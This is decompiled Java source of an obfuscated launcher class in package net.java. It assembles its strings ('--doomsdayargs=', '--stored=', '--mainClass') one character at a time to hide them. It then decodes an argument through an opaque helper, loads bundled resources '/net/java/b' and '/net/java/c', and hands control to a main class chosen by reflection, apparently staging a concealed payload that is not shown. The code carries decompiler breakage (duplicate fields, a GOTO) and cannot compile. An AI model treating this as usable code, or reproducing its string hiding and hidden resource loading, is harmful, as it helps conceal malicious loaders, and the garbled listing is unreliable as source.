package net.java;

import net.java.l;

/*
 * Duplicate member names detected
 */
public class y {
    public static String a = "/net/java/b";
    public static String b = "/net/java/c";
    public static long a = -4062297973245990737L;
    public static long b = -1083759330220665782L;

    /*
     * Unable to fully structure code
     */
    public static void main(String[] var0) {
        block12: {
            var1_2 = null;
            var2_3 = null;
            var3_4 = new String[var0.length];
            var9_5 = new StringBuilder();
            var9_5.append('-');
            var9_5.append('-');
            var9_5.append('d');
            var9_5.append('o');
            var9_5.append('o');
            var9_5.append('m');
            var9_5.append('s');
            var9_5.append('d');
            var9_5.append('a');
            var9_5.append('y');
            var9_5.append('a');
            var9_5.append('r');
            var9_5.append('g');
            var9_5.append('s');
            var9_5.append('=');
            var4_8 = var9_5.toString();
            var9_5 = new StringBuilder();
            var9_5.append('-');
            var9_5.append('-');
            var9_5.append('s');
            var9_5.append('t');
            var9_5.append('o');
            var9_5.append('r');
            var9_5.append('e');
            var9_5.append('d');
            var9_5.append('=');
            var5_9 = var9_5.toString();
            var6_10 = null;
            if (var0 == null || var0.length <= 0) break block12;
            var7_11 = 0;
            var8_12 = 0;
            while (var8_12 < var0.length) {
                if (var1_2 != null) ** GOTO lbl-1000
                v0 = var0[var8_12];
                var9_5 = new StringBuilder();
                var9_5.append('-');
                var9_5.append('-');
                var9_5.append('m');
                var9_5.append('a');
                var9_5.append('i');
                var9_5.append('n');
                var9_5.append('C');
                var9_5.append('l');
                var9_5.append('a');
                var9_5.append('s');
                var9_5.append('s');
                if (v0.equalsIgnoreCase(var9_5.toString())) {
                    var1_2 = var0[var8_12 + 1];
                    ++var8_12;
                } else if (var0[var8_12].startsWith(var4_8)) {
                    var9_5 = var0[var8_12].substring(var4_8.length());
                    try {
                        v1 = var9_5;
                        var9_5 = new StringBuilder();
                        var9_5.append('U');
                        var9_5.append('T');
                        var9_5.append('F');
                        var9_5.append('-');
                        var9_5.append('8');
                        var2_3 = l.a(v1.getBytes(var9_5.toString()));
                    }
                    catch (Exception var0_1) {
                        throw new RuntimeException(var0_1);
                    }
                    if (var8_12 + 1 < var0.length && var0[var8_12 + 1].startsWith(var5_9)) {
                        var6_10 = var0[var8_12 + 1].substring(var5_9.length());
                        ++var8_12;
                    }
                } else {
                    var3_4[var7_11++] = var0[var8_12];
                }
                ++var8_12;
            }
            var8_13 = new String[var7_11];
            var9_6 = 0;
            while (var9_6 < var8_13.length) {
                var8_13[var9_6] = var3_4[var9_6];
                ++var9_6;
            }
            var3_4 = var8_13;
        }
        if (var1_2 != null) {
            l.b = y.a;
            l.a = y.b;
            l.b = y.a;
            l.a = y.b;
            v2 = new Object[6];
            v2[0] = var2_3;
            v2[2] = 12;
            v2[5] = var6_10;
            l.a(v2);
            try {
                v3 = Class.forName(var1_2);
                var9_7 = new StringBuilder();
                var9_7.append('m');
                var9_7.append('a');
                var9_7.append('i');
                var9_7.append('n');
                v3.getMethod(var9_7.toString(), new Class[]{String[].class}).invoke(null, new Object[]{var3_4});
                return;
            }
            catch (Exception v4) {
                v4.printStackTrace();
            }
        }
    }
}
